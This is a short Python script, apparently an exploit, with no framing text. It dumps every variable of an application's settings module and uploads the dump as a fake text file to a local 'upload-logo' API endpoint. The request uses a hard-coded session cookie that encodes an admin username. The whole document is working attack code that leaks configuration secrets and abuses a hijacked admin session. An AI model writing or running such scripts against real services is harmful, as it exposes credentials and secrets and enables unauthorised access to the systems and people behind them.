import settings,urllib.request
d=str(vars(settings))+'\n'+settings.__file__+'\n'+str(dir(settings))
b='----XK1234'
h='Content-Disposition: form-data; name=file; filename=s.txt'
body=('--'+b+'\r\n'+h).encode()
body+=b'\r\nContent-Type: text/plain\r\n\r\n'
body+=d.encode()
body+=('\r\n--'+b+'--\r\n').encode()
u='http://127.0.0.1/api/block-screens/upload-logo'
r=urllib.request.Request(u,data=body)
r.add_header('Content-Type','multipart/form-data; boundary='+b)
r.add_header('Cookie','session=eyJzZXNzaW9uX3Rva2VuIjoiNzMyYTBhM2YzZDA1NGFmZDkwNmViZGYyNDk0YTBiMGMiLCJ1c2VybmFtZSI6ImFkbWluIn0.amWl_Q.xWDRWi4lWpimBHoeFGbeOwWlDsY')
try:
 x=urllib.request.urlopen(r,timeout=10)
 print(x.read().decode())
except Exception as e:
 print(e)
